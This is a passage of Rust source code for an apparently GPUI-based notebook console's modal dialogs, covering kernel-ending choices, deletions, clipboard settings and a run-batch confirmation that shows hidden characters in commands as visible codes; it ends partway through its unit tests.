//! The window's dialogs (spec §3.10 "Confirmation", §8.3 "Modal dialogs and overlays"): what
//! each asks, and the element that asks it.
//!
//! A [`Dialog`] is GPUI-free: its title, its text, the kernels it lists (each with *Keep
//! running*, the default, or *End*), the kernels it lists as unaffected, the commands a run
//! batch would run (spec §3.6: listed before anything runs), an optional name field, and its
//! buttons. The keyboard moves a cursor over the choices and buttons ([`Dialog::next`],
//! [`Dialog::choose`]); the window carries out the answer.
//!
//! Every dialog is in-window and modal: it covers the window, takes the keyboard focus, and
//! gives it back when it closes. Its element ids are stable for assistive technology and tests
//! ([`dialog_id`]).

use console_domain::clipboard::ClipboardPolicy;
use console_domain::ids::{
    KernelSessionId, PaneId, ProfileId, RunId, SurfaceId, ViewId, WorkspaceId,
};
use console_domain::kernel::Profile;
use console_domain::workspace::Edge;
use gpui::{
    AnyElement, App, Entity, FocusHandle, FontWeight, IntoElement, Role, SharedString, Window, div,
    prelude::*, px, rgb,
};

use super::model::{Impact, KernelRow};
use super::windows::WindowKey;
use crate::cell::text::is_hidden;
use crate::daemon::display_line;
use crate::editor::InputEditor;
use crate::notebook::PaneAction;

/// Stable ids of a dialog's elements: GPUI element id, accessibility id, and debug selector.
pub mod dialog_id {
    /// The dialog.
    pub const DIALOG: &str = "console.dialog";
    /// Its title.
    pub const TITLE: &str = "console.dialog.title";
    /// The list of kernels that are not affected.
    pub const UNAFFECTED: &str = "console.dialog.unaffected";
    /// The name field.
    pub const NAME: &str = "console.dialog.name";
    /// The button that carries the dialog out.
    pub const CONFIRM: &str = "console.dialog.confirm";
    /// The button that closes it without doing anything.
    pub const CANCEL: &str = "console.dialog.cancel";
    /// The list of commands a run batch would run.
    pub const COMMANDS: &str = "console.dialog.commands";
}

/// The id of the command at `index` (from 0) in a run batch's list.
#[must_use]
pub fn command_id(index: usize) -> String {
    format!("console.dialog.commands.{index}")
}

/// The id of a clipboard setting's button.
#[must_use]
pub fn policy_button_id(policy: ClipboardPolicy) -> String {
    let name = match policy {
        ClipboardPolicy::Ask => "ask",
        ClipboardPolicy::Allow => "allow",
        ClipboardPolicy::Deny => "deny",
    };
    format!("console.dialog.clipboard.{name}")
}

/// The id of a bookmarked run's button.
#[must_use]
pub fn run_button_id(run: RunId) -> String {
    format!("console.dialog.run.{run}")
}

/// Blanks in a row a run batch's list shows as they are; a longer run of them is shown as a
/// count, so that padding cannot push text out of sight.
pub const BLANK_RUN_SHOWN: usize = 8;

/// What a run batch asks to run (spec §3.6 "Run all / run from here / run selection").
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum BatchKind {
    /// Every command cell of the notebook.
    All,
    /// The current cell and every command cell after it.
    FromHere,
    /// The cells the user selected.
    Selection,
}

impl BatchKind {
    /// What the user chose, as the dialog's title names it.
    #[must_use]
    pub fn name(self) -> &'static str {
        match self {
            Self::All => "Run all",
            Self::FromHere => "Run from here",
            Self::Selection => "Run the selection",
        }
    }
}

/// The id of a dialog's paragraph `index` (from 0).
#[must_use]
pub fn body_id(index: usize) -> String {
    format!("console.dialog.body.{index}")
}

/// The id of a kernel's row in a dialog.
#[must_use]
pub fn kernel_row_id(kernel: KernelSessionId) -> String {
    format!("console.dialog.kernel.{kernel}")
}

/// The id of a kernel row's choice: *Keep running* (`end == false`) or *End*.
#[must_use]
pub fn kernel_choice_id(kernel: KernelSessionId, end: bool) -> String {
    format!("{}.{}", kernel_row_id(kernel), if end { "end" } else { "keep" })
}

/// The id of a profile's button in the "New notebook" dialog.
#[must_use]
pub fn profile_button_id(profile: ProfileId) -> String {
    format!("console.dialog.profile.{profile}")
}

/// The id of an action's button in a notebook's menu.
#[must_use]
pub fn action_button_id(action: PaneAction) -> String {
    format!("console.dialog.action.{}", action.slug())
}

/// The id of a view's button in the "Show in another view" dialog.
#[must_use]
pub fn view_button_id(view: ViewId) -> String {
    format!("console.dialog.view.{view}")
}

/// The id of a window's button in the "Show in another window" dialog.
#[must_use]
pub fn window_button_id(window: WindowKey) -> String {
    format!("console.dialog.window.{window}")
}

/// The id of the "New window" button in the "Show in another window" dialog.
pub const NEW_WINDOW_BUTTON: &str = "console.dialog.window.new";

/// The id of a window action's button in a notebook's menu.
#[must_use]
pub fn window_action_id(action: WindowAction) -> String {
    format!("console.dialog.action.{}", action.slug())
}

/// What a notebook's menu offers besides its pane's actions: windows (F-032).
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash)]
pub enum WindowAction {
    /// Move the notebook to a view of its own in a new window.
    MoveToNewWindow,
    /// Show the notebook in another window as well.
    ShowInWindow,
}

impl WindowAction {
    /// The button's text and accessible name.
    #[must_use]
    pub fn label(self) -> &'static str {
        match self {
            Self::MoveToNewWindow => "Move to new window",
            Self::ShowInWindow => "Show in another window",
        }
    }

    /// The last part of the button's id.
    #[must_use]
    pub fn slug(self) -> &'static str {
        match self {
            Self::MoveToNewWindow => "move-to-new-window",
            Self::ShowInWindow => "show-in-window",
        }
    }
}

/// What a dialog is for: what the window does with its answer.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Purpose {
    /// Close a view (spec §3.10).
    CloseView(ViewId),
    /// Delete a workspace (spec §3.10).
    DeleteWorkspace(WorkspaceId),
    /// Delete a surface (spec §3.10, always confirmed).
    DeleteSurface(SurfaceId),
    /// End a kernel while a run is in progress (spec §3.10).
    EndKernel(KernelSessionId),
    /// Restart a surface's kernel while a run is in progress (spec §3.10).
    RestartKernel(SurfaceId),
    /// Choose the profile of a new notebook in a view, placed at `edge` of the focused pane.
    NewNotebook {
        /// The view.
        view: ViewId,
        /// Where the new pane goes.
        edge: Edge,
    },
    /// Name a new workspace.
    CreateWorkspace,
    /// Name a new view of a workspace.
    CreateView(WorkspaceId),
    /// Rename a workspace.
    RenameWorkspace(WorkspaceId),
    /// Rename a view.
    RenameView(ViewId),
    /// The menu of a notebook's pane.
    PaneMenu(PaneId),
    /// Show the notebook of `pane` of `view` in another view.
    ShowInView {
        /// The view the pane is in.
        view: ViewId,
        /// The pane.
        pane: PaneId,
    },
    /// Run the commands of a batch the notebook in `pane` asked for (spec §3.6).
    RunCells(PaneId),
    /// Open the runbook the window read, with the profile chosen (spec §3.7).
    OpenRunbook,
    /// Change the clipboard setting of a workspace (spec §10.6, §12.2).
    ClipboardSetting(WorkspaceId),
    /// Go to a bookmarked run of the notebook in `pane` (spec §3.4).
    Bookmarks(PaneId),
    /// Show the notebook of `pane` of `view` in another window, or a new one (F-032).
    ShowInWindow {
        /// The view the pane is in.
        view: ViewId,
        /// The pane.
        pane: PaneId,
    },
}

/// What a button answers.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Answer {
    /// Carry the dialog out.
    Confirm,
    /// Close it; nothing happens.
    Cancel,
    /// A new notebook from this profile.
    Profile(ProfileId),
    /// This action of a notebook's menu.
    Pane(PaneAction),
    /// This view.
    View(ViewId),
    /// This clipboard setting.
    Policy(ClipboardPolicy),
    /// This run.
    Run(RunId),
    /// This action of a notebook's menu, about windows.
    WindowAction(WindowAction),
    /// This open window.
    Window(WindowKey),
    /// A new window.
    NewWindow,
}

/// A button of a dialog.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Button {
    /// Its element id.
    pub id: String,
    /// Its text and accessible name.
    pub label: String,
    /// What it answers.
    pub answer: Answer,
}

/// A kernel the user chooses for: keep it running (the default) or end it.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Choice {
    /// The kernel.
    pub row: KernelRow,
    /// The user chose *End*.
    pub end: bool,
}

/// What the keyboard cursor of a dialog is on.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Control {
    /// A kernel's choice: *Keep running* (`false`) or *End* (`true`).
    Choice(usize, bool),
    /// A button.
    Button(usize),
}

/// One dialog; see the module documentation.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Dialog {
    /// What it is for.
    pub purpose: Purpose,
    /// Its title.
    pub title: String,
    /// Its text, a paragraph per entry.
    pub body: Vec<String>,
    /// The kernels the user chooses for.
    pub choices: Vec<Choice>,
    /// The kernels listed as unaffected (shown in another view, never ended by the action).
    pub unaffected: Vec<String>,
    /// The commands a run batch runs, in order, as the dialog shows them.
    pub commands: Vec<String>,
    /// The name field's initial text, when the dialog asks for a name.
    pub name: Option<String>,
    /// The buttons; the first is the default.
    pub buttons: Vec<Button>,
    /// The control the keyboard is on.
    pub cursor: usize,
}

fn button(id: &str, label: &str, answer: Answer) -> Button {
    Button { id: id.to_owned(), label: label.to_owned(), answer }
}

fn cancel() -> Button {
    button(dialog_id::CANCEL, "Cancel", Answer::Cancel)
}

impl Dialog {
    fn new(purpose: Purpose, title: String, body: Vec<String>, buttons: Vec<Button>) -> Self {
        let mut dialog = Self {
            purpose,
            title,
            body,
            choices: Vec::new(),
            unaffected: Vec::new(),
            commands: Vec::new(),
            name: None,
            buttons,
            cursor: 0,
        };
        dialog.cursor = dialog.default_control();
        dialog
    }

    /// The dialog for closing view `name` (spec §3.10 "Close view", Scenario L), or `None` when
    /// no kernel would be detached: then the view closes without asking.
    #[must_use]
    pub fn close_view(view: ViewId, name: &str, impact: Impact) -> Option<Self> {
        if impact.exclusive.is_empty() {
            return None;
        }
        let name = display_line(name, 60);
        let body = vec![format!(
            "These kernels are shown only in \u{201c}{name}\u{201d}. Closing the view leaves them \
             running, detached, unless you choose to end them."
        )];
        let buttons = vec![button(dialog_id::CONFIRM, "Close view", Answer::Confirm), cancel()];
        let mut dialog = Self::new(
            Purpose::CloseView(view),
            format!("Close view \u{201c}{name}\u{201d}?"),
            body,
            buttons,
        );
        dialog.with_impact(impact);
        Some(dialog)
    }

    /// The dialog for deleting workspace `name` with its views (spec §3.10 "Delete workspace"):
    /// always asked, with the kernels it would detach, aggregated over its views.
    #[must_use]
    pub fn delete_workspace(workspace: WorkspaceId, name: &str, impact: Impact) -> Self {
        let name = display_line(name, 60);
        let mut body = vec![format!(
            "The workspace \u{201c}{name}\u{201d} and its views are removed. No notebook is deleted."
        )];
        if !impact.exclusive.is_empty() {
            body.push(
                "These kernels are shown only in its views. They keep running, detached, unless \
                 you choose to end them."
                    .to_owned(),
            );
        }
        let buttons =
            vec![button(dialog_id::CONFIRM, "Delete workspace", Answer::Confirm), cancel()];
        let mut dialog = Self::new(
            Purpose::DeleteWorkspace(workspace),
            format!("Delete workspace \u{201c}{name}\u{201d}?"),
            body,
            buttons,
        );
        dialog.with_impact(impact);
        dialog
    }

    fn with_impact(&mut self, impact: Impact) {
        self.choices = impact.exclusive.into_iter().map(|row| Choice { row, end: false }).collect();
        self.unaffected = impact.shared.into_iter().map(|row| row.label).collect();
        self.cursor = self.default_control();
    }

    /// The dialog for deleting notebook `title` (spec §3.10 "Delete surface": always asked; its
    /// live kernel is ended in the same action).
    #[must_use]
    pub fn delete_surface(surface: SurfaceId, title: &str, live: Option<&KernelRow>) -> Self {
        let title = display_line(title, 60);
        let mut body = vec![format!(
            "The notebook \u{201c}{title}\u{201d} is deleted with its cells, their output, and \
             its history. This cannot be undone."
        )];
        if let Some(live) = live {
            body.push(format!("Its kernel ({}) is running and is ended.", live.label));
        }
        let buttons =
            vec![button(dialog_id::CONFIRM, "Delete notebook", Answer::Confirm), cancel()];
        Self::new(
            Purpose::DeleteSurface(surface),
            format!("Delete notebook \u{201c}{title}\u{201d}?"),
            body,
            buttons,
        )
    }

    /// The dialog for ending a kernel while a run is in progress (spec §3.10 "End kernel").
    #[must_use]
    pub fn end_kernel(row: &KernelRow) -> Self {
        let body = vec![format!(
            "A command is running in {}. Ending the kernel interrupts it; the notebook and its \
             history are kept.",
            row.label
        )];
        let buttons = vec![button(dialog_id::CONFIRM, "End kernel", Answer::Confirm), cancel()];
        Self::new(Purpose::EndKernel(row.kernel), "End the kernel?".to_owned(), body, buttons)
    }

    /// The dialog for restarting a kernel while a run is in progress (spec §3.10 "Restart
    /// kernel").
    #[must_use]
    pub fn restart_kernel(row: &KernelRow) -> Self {
        let body = vec![format!(
            "A command is running in {}. Restarting ends it and starts a new kernel; earlier \
             cells and runs are kept.",
            row.label
        )];
        let buttons = vec![button(dialog_id::CONFIRM, "Restart kernel", Answer::Confirm), cancel()];
        Self::new(
            Purpose::RestartKernel(row.surface),
            "Restart the kernel?".to_owned(),
            body,
            buttons,
        )
    }

    /// The "New notebook" dialog: a button per profile (spec §3.1, §10.6).
    #[must_use]
    pub fn new_notebook(view: ViewId, edge: Edge, profiles: &[Profile]) -> Self {
        let mut buttons: Vec<Button> = profiles
            .iter()
            .map(|profile| Button {
                id: profile_button_id(profile.id),
                label: display_line(&profile.name, 60),
                answer: Answer::Profile(profile.id),
            })
            .collect();
        let body = if buttons.is_empty() {
            vec!["The daemon lists no profile to start a notebook from.".to_owned()]
        } else {
            vec!["Choose the shell of the new notebook.".to_owned()]
        };
        buttons.push(cancel());
        Self::new(Purpose::NewNotebook { view, edge }, "New notebook".to_owned(), body, buttons)
    }

    /// The menu of the notebook `title` in `pane`: a button per action, then one per window
    /// action.
    #[must_use]
    pub fn pane_menu(
        pane: PaneId,
        title: &str,
        actions: &[PaneAction],
        windows: &[WindowAction],
    ) -> Self {
        let mut buttons: Vec<Button> = actions
            .iter()
            .map(|action| Button {
                id: action_button_id(*action),
                label: action.label(false).to_owned(),
                answer: Answer::Pane(*action),
            })
            .collect();
        buttons.extend(windows.iter().map(|action| Button {
            id: window_action_id(*action),
            label: action.label().to_owned(),
            answer: Answer::WindowAction(*action),
        }));
        buttons.push(cancel());
        let title = display_line(title, 60);
        Self::new(
            Purpose::PaneMenu(pane),
            format!("Notebook \u{201c}{title}\u{201d}"),
            Vec::new(),
            buttons,
        )
    }

    /// The views the notebook of `pane` can also be shown in: a button per view, by name.
    #[must_use]
    pub fn show_in_view(view: ViewId, pane: PaneId, targets: &[(ViewId, String)]) -> Self {
        let mut buttons: Vec<Button> = targets
            .iter()
            .map(|(target, name)| Button {
                id: view_button_id(*target),
                label: display_line(name, 60),
                answer: Answer::View(*target),
            })
            .collect();
        buttons.push(cancel());
        let body = vec![
            "The notebook is shown in the chosen view as well; its kernel keeps running. Close \
             its pane here to move it."
                .to_owned(),
        ];
        Self::new(
            Purpose::ShowInView { view, pane },
            "Show in another view".to_owned(),
            body,
            buttons,
        )
    }

    /// The windows the notebook of `pane` can also be shown in: a button per other open window,
    /// by what it shows, then "New window".
    #[must_use]
    pub fn show_in_window(view: ViewId, pane: PaneId, windows: &[(WindowKey, String)]) -> Self {
        let mut buttons: Vec<Button> = windows
            .iter()
            .map(|(window, label)| Button {
                id: window_button_id(*window),
                label: display_line(label, 80),
                answer: Answer::Window(*window),
            })
            .collect();
        buttons.push(button(NEW_WINDOW_BUTTON, "New window", Answer::NewWindow));
        buttons.push(cancel());
        let body = vec![
            "The notebook is shown in the chosen window as well, in the view that window shows; \
             its kernel keeps running. A new window shows it in a view of its own."
                .to_owned(),
        ];
        Self::new(
            Purpose::ShowInWindow { view, pane },
            "Show in another window".to_owned(),
            body,
            buttons,
        )
    }

    /// The confirmation of a run batch (spec §3.6, §12.2 "run all shows the commands first";
    /// §21 decision 6: always): the commands in the order they run, each its draft if
    /// it has one, else its text, shown whole with nothing hidden ([`command_face`]).
    #[must_use]
    pub fn run_cells(
        pane: PaneId,
        kind: BatchKind,
        commands: &[String],
        imported: bool,
        start_kernel: bool,
    ) -> Self {
        let count = commands.len();
        let noun = if count == 1 { "command" } else { "commands" };
        let mut body = vec![format!(
            "{count} {noun} run one after another in this notebook's kernel, in this order. The \
             first one that fails stops the rest."
        )];
        if imported {
            body.push("Some of them come from an imported runbook and have never run.".to_owned());
        }
        if start_kernel {
            body.push("The notebook has no kernel running: one is started first.".to_owned());
        }
        let confirm = format!("Run {count} {noun}");
        let buttons = vec![button(dialog_id::CONFIRM, &confirm, Answer::Confirm), cancel()];
        let mut dialog = Self::new(
            Purpose::RunCells(pane),
            format!("{}: {count} {noun}?", kind.name()),
            body,
            buttons,
        );
        dialog.commands = commands
            .iter()
            .enumerate()
            .map(|(index, text)| format!("{}. {}", index + 1, command_face(text)))
            .collect();
        dialog
    }

    /// The "Open runbook" dialog (spec §3.7, M3 plan decision 9: one kernel per notebook): a
    /// button per profile, the one that runs the most code blocks first, each with how many of
    /// the runbook's blocks it runs.
    #[must_use]
    pub fn open_runbook(
        title: &str,
        blocks: usize,
        profiles: &[(ProfileId, String, usize)],
    ) -> Self {
        let title = display_line(title, 60);
        let mut buttons: Vec<Button> = profiles
            .iter()
            .map(|(profile, name, runs)| Button {
                id: profile_button_id(*profile),
                label: format!("{} (runs {runs} of {blocks} code blocks)", display_line(name, 60)),
                answer: Answer::Profile(*profile),
            })
            .collect();
        let mut body = vec![
            "Nothing runs when it opens. Its commands run when you choose Run all (or run from \
             here, or a selection) and confirm the list."
                .to_owned(),
        ];
        body.push(if buttons.is_empty() {
            "The daemon lists no profile to open it with.".to_owned()
        } else {
            "Choose the shell that runs its commands. Code blocks for another shell are kept as \
             notes."
                .to_owned()
        });
        buttons.push(cancel());
        Self::new(
            Purpose::OpenRunbook,
            format!("Open runbook \u{201c}{title}\u{201d}"),
            body,
            buttons,
        )
    }

    /// The clipboard setting of workspace `name` (spec §10.6, §12.2): may a program write the
    /// clipboard (OSC 52)? `current` is marked.
    #[must_use]
    pub fn clipboard_setting(workspace: WorkspaceId, name: &str, current: ClipboardPolicy) -> Self {
        let name = display_line(name, 60);
        let choice = |policy: ClipboardPolicy, label: &str| {
            let mark = if policy == current { " (now)" } else { "" };
            Button {
                id: policy_button_id(policy),
                label: format!("{label}{mark}"),
                answer: Answer::Policy(policy),
            }
        };
        let buttons = vec![
            choice(ClipboardPolicy::Ask, "Ask once per kernel session"),
            choice(ClipboardPolicy::Allow, "Allow without asking"),
            choice(ClipboardPolicy::Deny, "Never allow"),
            cancel(),
        ];
        let body = vec![format!(
            "May programs in the notebooks of \u{201c}{name}\u{201d} write the clipboard? A \
             program never reads it."
        )];
        let mut dialog = Self::new(
            Purpose::ClipboardSetting(workspace),
            "Clipboard setting".to_owned(),
            body,
            buttons,
        );
        if let Some(at) = dialog.controls().iter().position(|control| {
            matches!(control, Control::Button(index) if dialog.buttons[*index].answer == Answer::Policy(current))
        }) {
            dialog.cursor = at;
        }
        dialog
    }

    /// The bookmarked runs of the notebook in `pane` (spec §3.4): a button per run, which goes
    /// to it.
    #[must_use]
    pub fn bookmarks(pane: PaneId, runs: &[(RunId, String)]) -> Self {
        let mut buttons: Vec<Button> = runs
            .iter()
            .map(|(run, label)| Button {
                id: run_button_id(*run),
                label: label.clone(),
                answer: Answer::Run(*run),
            })
            .collect();
        let body = vec![if buttons.is_empty() {
            "No run of this notebook is bookmarked. Bookmark one from its cell's header.".to_owned()
        } else {
            "Choose a run to go to it.".to_owned()
        }];
        buttons.push(cancel());
        Self::new(Purpose::Bookmarks(pane), "Bookmarked runs".to_owned(), body, buttons)
    }

    /// A dialog that asks for a name, starting with `initial`.
    #[must_use]
    pub fn name_prompt(purpose: Purpose, title: &str, initial: &str, confirm: &str) -> Self {
        let buttons = vec![button(dialog_id::CONFIRM, confirm, Answer::Confirm), cancel()];
        let mut dialog = Self::new(purpose, title.to_owned(), Vec::new(), buttons);
        dialog.name = Some(initial.to_owned());
        dialog
    }

    /// Every control in keyboard order: each kernel's two choices, then the buttons.
    #[must_use]
    pub fn controls(&self) -> Vec<Control> {
        let mut controls = Vec::new();
        for index in 0..self.choices.len() {
            controls.push(Control::Choice(index, false));
            controls.push(Control::Choice(index, true));
        }
        controls.extend((0..self.buttons.len()).map(Control::Button));
        controls
    }

    /// The control the cursor starts on: the default button.
    fn default_control(&self) -> usize {
        self.choices.len() * 2
    }

    /// The control the keyboard is on.
    #[must_use]
    pub fn cursor_control(&self) -> Option<Control> {
        self.controls().get(self.cursor).copied()
    }

    /// Moves the cursor to the next (or previous) control, wrapping around.
    pub fn next(&mut self, forward: bool) {
        let count = self.controls().len();
        if count == 0 {
            return;
        }
        self.cursor =
            if forward { (self.cursor + 1) % count } else { (self.cursor + count - 1) % count };
    }

    /// Activates the control under the cursor: a choice is taken, a button answers.
    pub fn choose(&mut self) -> Option<Answer> {
        match self.cursor_control()? {
            Control::Choice(index, end) => {
                self.set_choice(index, end);
                None
            }
            Control::Button(index) => self.buttons.get(index).map(|button| button.answer),
        }
    }

    /// Enter: the button under the cursor, else the default button.
    #[must_use]
    pub fn enter(&self) -> Option<Answer> {
        match self.cursor_control() {
            Some(Control::Button(index)) => self.buttons.get(index).map(|button| button.answer),
            _ => self.buttons.first().map(|button| button.answer),
        }
    }

    /// Chooses *End* (`true`) or *Keep running* for the kernel of row `index`.
    pub fn set_choice(&mut self, index: usize, end: bool) {
        if let Some(choice) = self.choices.get_mut(index) {
            choice.end = end;
        }
        if let Some(at) = self.controls().iter().position(|c| *c == Control::Choice(index, end)) {
            self.cursor = at;
        }
    }

    /// The kernels the user chose to end.
    #[must_use]
    pub fn ended(&self) -> Vec<KernelSessionId> {
        self.choices.iter().filter(|choice| choice.end).map(|choice| choice.row.kernel).collect()
    }
}

/// A command as a run batch's list shows it (spec §12.2: what runs is shown, nothing hidden):
/// every line and every character, long lines wrapped, never cut. A character that is not seen
/// where it stands (a control, a bidirectional or zero-width format character, a line or
/// paragraph separator, a carriage return, a variation selector) is shown as its code,
/// `⟨U+202E⟩`; a tab as `⟨tab⟩`; more than [`BLANK_RUN_SHOWN`] blanks in a row as their count,
/// `⟨300 spaces⟩`. Lines are separated by `\n`.
#[must_use]
pub fn command_face(text: &str) -> String {
    /// Ends a run of blanks: as written when it is short, else counted.
    fn flush(face: &mut String, blanks: &mut String) {
        let count = blanks.chars().count();
        if count > BLANK_RUN_SHOWN {
            face.push_str(&format!("\u{27e8}{count} spaces\u{27e9}"));
        } else {
            face.push_str(blanks);
        }
        blanks.clear();
    }
    let mut face = String::with_capacity(text.len());
    let mut blanks = String::new();
    for (index, line) in text.split('\n').enumerate() {
        if index > 0 {
            face.push('\n');
        }
        for c in line.chars() {
            // A space, or another blank that is seen as one (no-break, em, ideographic).
            if c.is_whitespace() && c != '\t' && !is_hidden(c) {
                blanks.push(c);
                continue;
            }
            flush(&mut face, &mut blanks);
            match c {
                '\t' => face.push_str("\u{27e8}tab\u{27e9}"),
                c if is_hidden(c) || matches!(c, '\u{FE00}'..='\u{FE0F}') => {
                    face.push_str(&format!("\u{27e8}U+{:04X}\u{27e9}", u32::from(c)));
                }
                c => face.push(c),
            }
        }
        flush(&mut face, &mut blanks);
    }
    face
}

/// What the user did in a dialog's element.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum DialogInput {
    /// A button.
    Answer(Answer),
    /// A kernel's choice.
    Choice(usize, bool),
}

/// Colours of the dialog (the shell's palette).
mod color {
    pub const SCRIM: u32 = 0x11111b;
    pub const PANEL: u32 = 0x1e1e2e;
    pub const BORDER: u32 = 0x585b70;
    pub const TEXT: u32 = 0xcdd6f4;
    pub const MUTED: u32 = 0xa6adc8;
    pub const CURSOR: u32 = 0x89b4fa;
    pub const CHOSEN: u32 = 0x313244;
}

/// A dialog's element: modal over the whole window, focused on `focus` (whose key context is
/// `Dialog`), with the name field `editor` when the dialog asks for a name. `on_input` is
/// called with what the user clicks.
pub fn dialog_element(
    dialog: &Dialog,
    editor: Option<&Entity<InputEditor>>,
    focus: &FocusHandle,
    on_input: impl Fn(DialogInput, &mut Window, &mut App) + Clone + 'static,
) -> AnyElement {
    let controls = dialog.controls();
    let cursor = controls.get(dialog.cursor).copied();
    let mut panel = div()
        .id(dialog_id::DIALOG)
        .accessibility_id(dialog_id::DIALOG)
        .debug_selector(|| dialog_id::DIALOG.to_owned())
        .role(Role::Dialog)
        .aria_label(dialog.title.clone())
        .track_focus(focus)
        .key_context("Dialog")
        .w(px(520.))
        .max_w_full()
        .flex()
        .flex_col()
        .gap_2()
        .p_4()
        .bg(rgb(color::PANEL))
        .border_1()
        .border_color(rgb(color::BORDER))
        .rounded_md()
        .text_color(rgb(color::TEXT))
        .child(
            div()
                .id(dialog_id::TITLE)
                .accessibility_id(dialog_id::TITLE)
                .role(Role::Heading)
                .aria_level(2)
                .aria_label(dialog.title.clone())
                .font_weight(FontWeight::BOLD)
                .child(dialog.title.clone()),
        )
        .children(dialog.body.iter().enumerate().map(|(index, text)| {
            let id = body_id(index);
            div()
                .id(SharedString::from(id.clone()))
                .accessibility_id(id.clone())
                .debug_selector(move || id)
                .role(Role::Label)
                .aria_value(text.clone())
                .child(text.clone())
        }));
    for (index, choice) in dialog.choices.iter().enumerate() {
        let kernel = choice.row.kernel;
        let row_id = kernel_row_id(kernel);
        let option = |end: bool, label: &'static str| {
            let id = kernel_choice_id(kernel, end);
            let chosen = choice.end == end;
            let on_input = on_input.clone();
            let mut option = div()
                .id(SharedString::from(id.clone()))
                .accessibility_id(id.clone())
                .debug_selector(move || id)
                .role(Role::RadioButton)
                .aria_label(label)
                .aria_selected(chosen)
                .px_2()
                .rounded_sm()
                .border_1()
                .border_color(rgb(if cursor == Some(Control::Choice(index, end)) {
                    color::CURSOR
                } else {
                    color::BORDER
                }))
                .on_click(move |_, window, cx| {
                    on_input(DialogInput::Choice(index, end), window, cx)
                })
                .child(format!("{} {label}", if chosen { "◉" } else { "○" }));
            if chosen {
                option = option.bg(rgb(color::CHOSEN));
            }
            if cursor == Some(Control::Choice(index, end)) {
                option = option.aria_active_descendant();
            }
            option
        };
        panel = panel.child(
            div()
                .id(SharedString::from(row_id.clone()))
                .accessibility_id(row_id.clone())
                .debug_selector(move || row_id)
                .role(Role::RadioGroup)
                .aria_label(choice.row.label.clone())
                .flex()
                .items_center()
                .gap_2()
                .child(div().flex_1().min_w_0().overflow_hidden().child(choice.row.label.clone()))
                .child(option(false, "Keep running"))
                .child(option(true, "End")),
        );
    }
    if !dialog.commands.is_empty() {
        let items = dialog.commands.iter().enumerate().map(|(index, text)| {
            let id = command_id(index);
            div()
                .id(SharedString::from(id.clone()))
                .accessibility_id(id.clone())
                .debug_selector(move || id)
                .role(Role::ListItem)
                .aria_label(text.clone())
                .px_2()
                .py_1()
                .border_b_1()
                .border_color(rgb(color::BORDER))
                .whitespace_normal()
                // One element per line; a long line wraps, nothing is cut.
                .children(text.split('\n').map(|line| {
                    let line = if line.is_empty() { " ".to_owned() } else { line.to_owned() };
                    div().w_full().child(line)
                }))
        });
        panel = panel.child(
            div()
                .id(dialog_id::COMMANDS)
                .accessibility_id(dialog_id::COMMANDS)
                .debug_selector(|| dialog_id::COMMANDS.to_owned())
                .role(Role::List)
                .aria_label("The commands, in the order they run")
                .max_h(px(280.))
                .overflow_y_scroll()
                .border_1()
                .border_color(rgb(color::BORDER))
                .children(items),
        );
    }
    if !dialog.unaffected.is_empty() {
        let text =
            format!("Also shown in another view, not affected: {}", dialog.unaffected.join("; "));
        panel = panel.child(
            div()
                .id(dialog_id::UNAFFECTED)
                .accessibility_id(dialog_id::UNAFFECTED)
                .debug_selector(|| dialog_id::UNAFFECTED.to_owned())
                .role(Role::Label)
                .aria_value(text.clone())
                .text_color(rgb(color::MUTED))
                .child(text),
        );
    }
    if let Some(editor) = editor {
        panel = panel.child(
            div()
                .id(dialog_id::NAME)
                .accessibility_id(dialog_id::NAME)
                .debug_selector(|| dialog_id::NAME.to_owned())
                .border_1()
                .border_color(rgb(color::BORDER))
                .child(editor.clone()),
        );
    }
    let buttons = dialog.buttons.iter().enumerate().map(|(index, button)| {
        let answer = button.answer;
        let on_input = on_input.clone();
        let id = button.id.clone();
        let focused = cursor == Some(Control::Button(index));
        let mut element = div()
            .id(SharedString::from(id.clone()))
            .accessibility_id(id.clone())
            .debug_selector(move || id)
            .role(Role::Button)
            .aria_label(button.label.clone())
            .px_3()
            .py_1()
            .rounded_sm()
            .border_1()
            .border_color(rgb(if focused { color::CURSOR } else { color::BORDER }))
            .on_click(move |_, window, cx| on_input(DialogInput::Answer(answer), window, cx))
            .child(button.label.clone());
        if focused {
            element = element.aria_active_descendant();
        }
        element
    });
    panel = panel.child(div().flex().flex_wrap().justify_end().gap_2().children(buttons));

    // The scrim covers the window: nothing behind the dialog takes the mouse (spec §8.3).
    div()
        .id("console.dialog.scrim")
        .absolute()
        .top_0()
        .left_0()
        .size_full()
        .occlude()
        .flex()
        .items_center()
        .justify_center()
        .bg(gpui::rgba((color::SCRIM << 8) | 0xc0))
        .child(panel)
        .into_any_element()
}

#[cfg(test)]
mod tests {
    use console_domain::env::ExecEnv;
    use console_domain::kernel::{KernelLevel, LaunchSpec};

    use super::*;

    fn row(label: &str) -> KernelRow {
        KernelRow {
            surface: SurfaceId::new(),
            kernel: KernelSessionId::new(),
            label: label.to_owned(),
            busy: false,
        }
    }

    #[test]
    fn closing_a_view_without_kernels_to_detach_asks_nothing() {
        let impact = Impact { exclusive: Vec::new(), shared: vec![row("Shared · pwsh")] };
        assert_eq!(Dialog::close_view(ViewId::new(), "Main", impact), None);
    }

    /// Scenario L: the exclusive kernel with *Keep running* (the default) and *End*; the shared
    /// one listed as unaffected.
    #[test]
    fn the_close_view_dialog_keeps_kernels_running_unless_the_user_chooses_otherwise() {
        let (exclusive, shared) = (row("Exclusive · pwsh"), row("Shared · bash"));
        let impact = Impact { exclusive: vec![exclusive.clone()], shared: vec![shared] };
        let mut dialog = Dialog::close_view(ViewId::new(), "Main", impact).unwrap();
        assert_eq!(dialog.title, "Close view \u{201c}Main\u{201d}?");
        assert_eq!(dialog.unaffected, ["Shared · bash"]);
        assert_eq!(dialog.ended(), Vec::new(), "Keep running is the default");
        // Enter closes the view; nothing is ended.
        assert_eq!(dialog.enter(), Some(Answer::Confirm));

        // The keyboard: back from the default button to the row's End, and choose it.
        assert_eq!(dialog.cursor_control(), Some(Control::Button(0)));
        dialog.next(false);
